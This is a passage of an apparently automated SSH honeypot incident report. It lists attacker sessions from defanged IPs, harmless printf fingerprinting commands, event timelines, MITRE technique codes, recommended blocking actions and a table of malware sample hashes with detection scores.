| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_904336f84ffa41ce61ce2b6802c95e61_small_control'"'"' '"'"'check_904336f84ffa41ce61ce2b6802c95e61'"'"'', printf '\n%s|%s\n' 'check_904336f84ffa41ce61ce2b6802c95e61_small_control' 'check_904336f84ffa41ce61ce2b6802c95e61', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_904336f84ffa41ce61ce2b6802c95e61_small_math'"'"' "$((43*199+72))"', (43*199+72, printf '\n%s|%s\n' 'check_904336f84ffa41ce61ce2b6802c95e61_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:43:07` | `cowrie.session.connect` |
| `2026-12-18 01:43:08` | `cowrie.client.version` |
| `2026-12-18 01:43:08` | `cowrie.client.kex` |
| `2026-12-18 01:43:11` | `cowrie.login.success` |
| `2026-12-18 01:43:13` | `cowrie.client.size` |
| `2026-12-18 01:43:13` | `cowrie.session.params` |
| `2026-12-18 01:43:15` | `cowrie.command.input` |
| `2026-12-18 01:43:15` | `cowrie.command.input` |
| `2026-12-18 01:43:15` | `cowrie.command.input` |
| `2026-12-18 01:43:15` | `cowrie.command.input` |
| `2026-12-18 01:43:15` | `cowrie.command.input` |
| `2026-12-18 01:43:15` | `cowrie.command.input` |
| `2026-12-18 01:43:15` | `cowrie.command.input` |
| `2026-12-18 01:43:15` | `cowrie.command.input` |
| `2026-12-18 01:43:15` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9b50804834b9

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-18 01:45 |
| **Last Seen** | 2026-12-18 01:45 |
| **Session Duration** | 24s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_a59b89d6a4c9e10566d52baef5c0bb56_small_control'"'"' '"'"'check_a59b89d6a4c9e10566d52baef5c0bb56'"'"'', printf '\n%s|%s\n' 'check_a59b89d6a4c9e10566d52baef5c0bb56_small_control' 'check_a59b89d6a4c9e10566d52baef5c0bb56', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_a59b89d6a4c9e10566d52baef5c0bb56_small_math'"'"' "$((522*602+7))"', (522*602+7, printf '\n%s|%s\n' 'check_a59b89d6a4c9e10566d52baef5c0bb56_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:45:15` | `cowrie.session.connect` |
| `2026-12-18 01:45:16` | `cowrie.client.version` |
| `2026-12-18 01:45:16` | `cowrie.client.kex` |
| `2026-12-18 01:45:19` | `cowrie.login.success` |
| `2026-12-18 01:45:21` | `cowrie.client.size` |
| `2026-12-18 01:45:22` | `cowrie.session.params` |
| `2026-12-18 01:45:23` | `cowrie.command.input` |
| `2026-12-18 01:45:23` | `cowrie.command.input` |
| `2026-12-18 01:45:23` | `cowrie.command.input` |
| `2026-12-18 01:45:23` | `cowrie.command.input` |
| `2026-12-18 01:45:23` | `cowrie.command.input` |
| `2026-12-18 01:45:23` | `cowrie.command.input` |
| `2026-12-18 01:45:23` | `cowrie.command.input` |
| `2026-12-18 01:45:23` | `cowrie.command.input` |
| `2026-12-18 01:45:23` | `cowrie.command.input` |
| … | _26 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-fbb35914968e

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-18 01:47 |
| **Last Seen** | 2026-12-18 01:47 |
| **Session Duration** | 14s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_de1b6999ff72d8bc4d227fd53be484f4_small_control'"'"' '"'"'check_de1b6999ff72d8bc4d227fd53be484f4'"'"'', printf '\n%s|%s\n' 'check_de1b6999ff72d8bc4d227fd53be484f4_small_control' 'check_de1b6999ff72d8bc4d227fd53be484f4', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_de1b6999ff72d8bc4d227fd53be484f4_small_math'"'"' "$((31*277+18))"', (31*277+18, printf '\n%s|%s\n' 'check_de1b6999ff72d8bc4d227fd53be484f4_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:47:23` | `cowrie.session.connect` |
| `2026-12-18 01:47:23` | `cowrie.client.version` |
| `2026-12-18 01:47:23` | `cowrie.client.kex` |
| `2026-12-18 01:47:27` | `cowrie.login.success` |
| `2026-12-18 01:47:29` | `cowrie.client.size` |
| `2026-12-18 01:47:30` | `cowrie.session.params` |
| `2026-12-18 01:47:31` | `cowrie.command.input` |
| `2026-12-18 01:47:31` | `cowrie.command.input` |
| `2026-12-18 01:47:31` | `cowrie.command.input` |
| `2026-12-18 01:47:31` | `cowrie.command.input` |
| `2026-12-18 01:47:31` | `cowrie.command.input` |
| `2026-12-18 01:47:31` | `cowrie.command.input` |
| `2026-12-18 01:47:31` | `cowrie.command.input` |
| `2026-12-18 01:47:31` | `cowrie.command.input` |
| `2026-12-18 01:47:31` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bb2e9f430c98

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-18 01:49 |
| **Last Seen** | 2026-12-18 01:49 |
| **Session Duration** | 12s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_6e4a5fdcab493fda4112339ee72946e8_small_control'"'"' '"'"'check_6e4a5fdcab493fda4112339ee72946e8'"'"'', printf '\n%s|%s\n' 'check_6e4a5fdcab493fda4112339ee72946e8_small_control' 'check_6e4a5fdcab493fda4112339ee72946e8', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_6e4a5fdcab493fda4112339ee72946e8_small_math'"'"' "$((319*757+8))"', (319*757+8, printf '\n%s|%s\n' 'check_6e4a5fdcab493fda4112339ee72946e8_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:49:28` | `cowrie.session.connect` |
| `2026-12-18 01:49:28` | `cowrie.client.version` |
| `2026-12-18 01:49:28` | `cowrie.client.kex` |
| `2026-12-18 01:49:32` | `cowrie.login.success` |
| `2026-12-18 01:49:34` | `cowrie.client.size` |
| `2026-12-18 01:49:35` | `cowrie.session.params` |
| `2026-12-18 01:49:36` | `cowrie.command.input` |
| `2026-12-18 01:49:36` | `cowrie.command.input` |
| `2026-12-18 01:49:36` | `cowrie.command.input` |
| `2026-12-18 01:49:36` | `cowrie.command.input` |
| `2026-12-18 01:49:36` | `cowrie.command.input` |
| `2026-12-18 01:49:36` | `cowrie.command.input` |
| `2026-12-18 01:49:36` | `cowrie.command.input` |
| `2026-12-18 01:49:36` | `cowrie.command.input` |
| `2026-12-18 01:49:36` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9d101aa0eb20

| Field | Detail |
|---|---|
| **Source IP** | `128.1.132[.]17` |
| **First Seen** | 2026-12-18 01:50 |
| **Last Seen** | 2026-12-18 01:50 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: */*` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:50:35` | `cowrie.session.connect` |
| `2026-12-18 01:50:35` | `cowrie.login.success` |
| `2026-12-18 01:50:36` | `cowrie.session.params` |
| `2026-12-18 01:50:36` | `cowrie.command.input` |
| `2026-12-18 01:50:36` | `cowrie.command.failed` |
| `2026-12-18 01:50:36` | `cowrie.command.input` |
| `2026-12-18 01:50:36` | `cowrie.log.closed` |
| `2026-12-18 01:50:36` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `128.1.132[.]17` to AbuseIPDB if not already reported
- [ ] Block `128.1.132[.]17` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-879b8e189209

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-18 01:51 |
| **Last Seen** | 2026-12-18 01:51 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_d46e967c921d6313180a9701d1f3d3ba_small_control'"'"' '"'"'check_d46e967c921d6313180a9701d1f3d3ba'"'"'', printf '\n%s|%s\n' 'check_d46e967c921d6313180a9701d1f3d3ba_small_control' 'check_d46e967c921d6313180a9701d1f3d3ba', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_d46e967c921d6313180a9701d1f3d3ba_small_math'"'"' "$((545*867+63))"', (545*867+63, printf '\n%s|%s\n' 'check_d46e967c921d6313180a9701d1f3d3ba_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:51:28` | `cowrie.session.connect` |
| `2026-12-18 01:51:29` | `cowrie.client.version` |
| `2026-12-18 01:51:29` | `cowrie.client.kex` |
| `2026-12-18 01:51:32` | `cowrie.login.success` |
| `2026-12-18 01:51:35` | `cowrie.client.size` |
| `2026-12-18 01:51:36` | `cowrie.session.params` |
| `2026-12-18 01:51:36` | `cowrie.command.input` |
| `2026-12-18 01:51:36` | `cowrie.command.input` |
| `2026-12-18 01:51:36` | `cowrie.command.input` |
| `2026-12-18 01:51:36` | `cowrie.command.input` |
| `2026-12-18 01:51:36` | `cowrie.command.input` |
| `2026-12-18 01:51:36` | `cowrie.command.input` |
| `2026-12-18 01:51:36` | `cowrie.command.input` |
| `2026-12-18 01:51:36` | `cowrie.command.input` |
| `2026-12-18 01:51:36` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e54ee4a90e94

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-18 01:53 |
| **Last Seen** | 2026-12-18 01:53 |
| **Session Duration** | 10s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_396658c93c1905ae1e1d73ca672adf08_small_control'"'"' '"'"'check_396658c93c1905ae1e1d73ca672adf08'"'"'', printf '\n%s|%s\n' 'check_396658c93c1905ae1e1d73ca672adf08_small_control' 'check_396658c93c1905ae1e1d73ca672adf08', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_396658c93c1905ae1e1d73ca672adf08_small_math'"'"' "$((737*928+48))"', (737*928+48, printf '\n%s|%s\n' 'check_396658c93c1905ae1e1d73ca672adf08_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:53:27` | `cowrie.session.connect` |
| `2026-12-18 01:53:27` | `cowrie.client.version` |
| `2026-12-18 01:53:27` | `cowrie.client.kex` |
| `2026-12-18 01:53:31` | `cowrie.login.success` |
| `2026-12-18 01:53:33` | `cowrie.client.size` |
| `2026-12-18 01:53:34` | `cowrie.session.params` |
| `2026-12-18 01:53:34` | `cowrie.command.input` |
| `2026-12-18 01:53:34` | `cowrie.command.input` |
| `2026-12-18 01:53:34` | `cowrie.command.input` |
| `2026-12-18 01:53:34` | `cowrie.command.input` |
| `2026-12-18 01:53:34` | `cowrie.command.input` |
| `2026-12-18 01:53:34` | `cowrie.command.input` |
| `2026-12-18 01:53:35` | `cowrie.command.input` |
| `2026-12-18 01:53:35` | `cowrie.command.input` |
| `2026-12-18 01:53:35` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9c9bc37125b3

| Field | Detail |
|---|---|
| **Source IP** | `183.56.216[.]153` |
| **First Seen** | 2026-12-18 01:55 |
| **Last Seen** | 2026-12-18 01:55 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:55:18` | `cowrie.session.connect` |
| `2026-12-18 01:55:18` | `cowrie.client.version` |
| `2026-12-18 01:55:18` | `cowrie.client.kex` |
| `2026-12-18 01:55:19` | `cowrie.login.success` |
| `2026-12-18 01:55:19` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `183.56.216[.]153` to AbuseIPDB if not already reported
- [ ] Block `183.56.216[.]153` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (23) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-0d22f7a7b698 | HIGH | `92.118.39[.]77` | 2026-12-18 01:57 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8f67b4f14fae | HIGH | `92.118.39[.]77` | 2026-12-18 01:59 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7c1dc62a205b | HIGH | `92.118.39[.]77` | 2026-12-18 02:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-296d76de393e | HIGH | `118.99.124[.]243` | 2026-12-18 02:01 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ff07fcc1577b | HIGH | `92.118.39[.]77` | 2026-12-18 02:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-705aeab42f39 | HIGH | `92.118.39[.]77` | 2026-12-18 02:05 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-97e92def4dc3 | HIGH | `92.118.39[.]77` | 2026-12-18 02:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-90021975fb27 | HIGH | `92.118.39[.]77` | 2026-12-18 02:09 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a7e3c446f14b | HIGH | `77.90.185[.]29` | 2026-12-18 02:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-892becc29ddd | HIGH | `80.94.95[.]118` | 2026-12-18 02:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-90e7e9d06b06 | HIGH | `92.118.39[.]77` | 2026-12-18 02:11 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6582b4442a91 | HIGH | `92.118.39[.]77` | 2026-12-18 02:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b69aa58f8eb0 | HIGH | `65.49.1[.]66` | 2026-12-18 02:14 | Y | 3 | 0 | `T1078` |
| IR-38d86503e277 | HIGH | `92.118.39[.]77` | 2026-12-18 02:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b65672cc9091 | HIGH | `92.118.39[.]77` | 2026-12-18 02:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-fbb4b873230d | HIGH | `92.118.39[.]77` | 2026-12-18 02:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9c97473f3a1e | HIGH | `92.118.39[.]77` | 2026-12-18 02:20 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-30927fe90668 | HIGH | `92.118.39[.]77` | 2026-12-18 02:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-57c26ede8c9d | HIGH | `92.118.39[.]77` | 2026-12-18 02:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4b7b4fd5b41f | HIGH | `94.125.103[.]130` | 2026-12-18 02:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2961ffcf10f5 | HIGH | `92.118.39[.]77` | 2026-12-18 02:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-29393a1efec4 | HIGH | `92.118.39[.]77` | 2026-12-18 02:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d64541f6ed2f | HIGH | `45.198.224[.]192` | 2026-12-18 02:48 | Y | 2 | 0 | `T1078` |

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `186.195.16[.]41` | **2** | 2026-12-18 00:00 | 2026-12-18 02:01 | 3m | 0 | `T1592` | 🟢 LOW |
| `101.126.55[.]95` | 1 | 2026-12-18 00:36 | 2026-12-18 00:38 | 120s | 0 | `T1592` | 🟢 LOW |
| `104.238.118[.]239` | 1 | 2026-12-18 00:47 | 2026-12-18 00:47 | 16s | 0 | `T1592` | 🟢 LOW |
| `118.99.124[.]243` | 1 | 2026-12-18 02:01 | 2026-12-18 02:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `128.1.132[.]17` | 1 | 2026-12-18 01:50 | 2026-12-18 01:50 | 7s | 0 | `T1592` | 🟢 LOW |
| `128.75.244[.]53` | 1 | 2026-12-18 02:05 | 2026-12-18 02:05 | 0s | 0 | `T1592` | 🟢 LOW |
| `146.120.225[.]191` | 1 | 2026-12-18 01:45 | 2026-12-18 01:45 | 0s | 0 | `T1592` | 🟢 LOW |
| `151.243.11[.]136` | 1 | 2026-12-18 00:17 | 2026-12-18 00:17 | 4s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]222` | 1 | 2026-12-18 01:08 | 2026-12-18 01:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `184.192.226[.]13` | 1 | 2026-12-18 00:23 | 2026-12-18 00:23 | 3s | 0 | `T1592` | 🟢 LOW |
| `193.107.135[.]128` | 1 | 2026-12-18 01:08 | 2026-12-18 01:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `207.204.114[.]106` | 1 | 2026-12-18 02:16 | 2026-12-18 02:16 | 0s | 0 | `T1592` | 🟢 LOW |
| `221.229.218[.]50` | 1 | 2026-12-18 01:27 | 2026-12-18 01:29 | 120s | 0 | `T1592` | 🟢 LOW |
| `45.33.80[.]243` | 1 | 2026-12-18 00:36 | 2026-12-18 00:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.207[.]110` | 1 | 2026-12-18 00:36 | 2026-12-18 00:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `47.120.30[.]67` | 1 | 2026-12-18 01:47 | 2026-12-18 01:49 | 79s | 0 | `T1592` | 🟢 LOW |
| `47.120.4[.]180` | 1 | 2026-12-18 00:01 | 2026-12-18 00:01 | 24s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]31` | 1 | 2026-12-18 00:57 | 2026-12-18 00:57 | 4s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]62` | 1 | 2026-12-18 01:23 | 2026-12-18 01:23 | 2s | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | 1 | 2026-12-18 02:28 | 2026-12-18 02:30 | 120s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]77` | 1 | 2026-12-18 01:55 | 2026-12-18 01:55 | 5s | 1 | `T1110.001 · T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
